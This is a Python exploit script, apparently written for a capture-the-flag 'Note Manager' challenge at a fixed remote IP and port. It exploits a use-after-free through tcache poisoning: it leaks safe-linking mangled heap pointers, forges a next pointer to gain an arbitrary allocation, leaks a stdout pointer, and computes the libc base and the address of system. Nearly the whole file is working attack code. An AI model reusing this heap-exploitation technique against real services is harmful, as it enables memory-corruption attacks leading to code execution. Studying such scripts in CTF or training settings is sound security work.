#!/usr/bin/env python3
"""Robust experimental framework for Note Manager UAF exploitation."""
import socket, time, re, struct, sys

HOST, PORT = '34.87.191.188', 9006

def p64(x): return struct.pack('<Q', x & 0xffffffffffffffff)
def u64(d, i=0): return int.from_bytes(d[i:i+8], 'little')

class Conn:
    def __init__(self, timeout=8):
        self.s = socket.create_connection((HOST, PORT), timeout=timeout)
        self.s.settimeout(timeout)
        self.buf = b''
        self.expect(b'> ')
    def expect(self, token, timeout=8):
        end = time.time() + timeout
        while token not in self.buf and time.time() < end:
            try:
                d = self.s.recv(8192)
                if not d: break
                self.buf += d
            except socket.timeout: pass
        i = self.buf.find(token)
        if i < 0:
            r = self.buf; self.buf = b''; return r
        r = self.buf[:i+len(token)]; self.buf = self.buf[i+len(token):]
        return r
    def send(self, d): self.s.sendall(d)
    def add(self, i, sz, content):
        self.send(b'1\n'); self.expect(b'Index: '); self.send(f'{i}\n'.encode())
        self.expect(b'Size: '); self.send(f'{sz}\n'.encode()); self.expect(b'Content: ')
        self.send(content); return self.expect(b'> ')
    def edit(self, i, content):
        self.send(b'2\n'); self.expect(b'Index: '); self.send(f'{i}\n'.encode())
        self.expect(b'Content: '); self.send(content); return self.expect(b'> ')
    def show(self, i):
        self.send(b'3\n'); self.expect(b'Index: '); self.send(f'{i}\n'.encode())
        return self.expect(b'> ')
    def delete(self, i):
        self.send(b'4\n'); self.expect(b'Index: '); self.send(f'{i}\n'.encode())
        return self.expect(b'> ')
    def menu(self, n):
        self.send(f'{n}\n'.encode()); return self.expect(b'> ')
    def raw(self, data, wait=1.0):
        self.send(data)
        self.s.settimeout(wait)
        try: return self.s.recv(65536)
        except: return b''

def dump(r):
    m = re.search(rb'Content: (.*?)\n\n', r, re.S)
    return m.group(1) if m else b''

def poison(c, size, target, idx_head=1, idx_second=0, idx_new1=2, idx_new2=3,
           fill1=b'Z'*32, fill2=b'Z'*32):
    """Free two same-size chunks, poison head's next to target, allocate twice."""
    c.add(idx_second, size, b'A'*size); c.add(idx_head, size, b'B'*size)
    c.delete(idx_second); c.delete(idx_head)
    d_second = dump(c.show(idx_second)); d_head = dump(c.show(idx_head))
    m_second = u64(d_second); key = u64(d_second, 8); m_head = u64(d_head)
    # chunk addresses: second-freed chunk is head of list after both frees? 
    # After free(0), free(1): tcache head=chunk1, next=chunk0.
    # show(0) -> chunk0 (second in list), its fd = chunk0>>12 (mangled with NULL)
    # show(1) -> chunk1 (head), its fd = PROTECT(chunk1, chunk0) = (chunk1>>12)^chunk0
    # So chunk0 = m_head ^ m_second (if chunk1>>12 == m_second)
    c0 = m_head ^ m_second
    if (c0 >> 12) != m_second:
        c0 = m_head ^ (m_second + 1)
    c1 = c0 + ((size + 15)//16*16)
    hi = m_second  # chunk1>>12
    mangled = hi ^ target
    c.edit(idx_head, p64(mangled)+p64(key))
    r1 = c.add(idx_new1, size, fill1)
    r2 = c.add(idx_new2, size, fill2)
    return dict(c0=c0, c1=c1, hi=hi, key=key, m_second=m_second, m_head=m_head,
                r1=r1, r2=r2)

if __name__ == '__main__':
    c = Conn()
    # Phase 1: poison to 0x404070, leak stdout pointer at 0x404080
    r = poison(c, 32, 0x404070)
    print('[+] phase1', {k:hex(v) if isinstance(v,int) else repr(v)[:40] for k,v in r.items()})
    d = dump(c.show(3))
    print('[+] leaked bytes at 0x404070:', d[:32].hex())
    P = u64(d, 16)
    base = P - 0x2355c0
    print(f'[+] stdout_ptr={P:#x} base={base:#x} system={base+0x5c4c0:#x}')
    assert base & 0xfff == 0, 'base not aligned'
    # Save for later experiments
    import json
    json.dump(dict(base=base, c0=r['c0'], c1=r['c1'], hi=r['hi'], key=r['key']),
              open('/home/tong/ctf-repo/Web/NoteManager/state.json','w'))
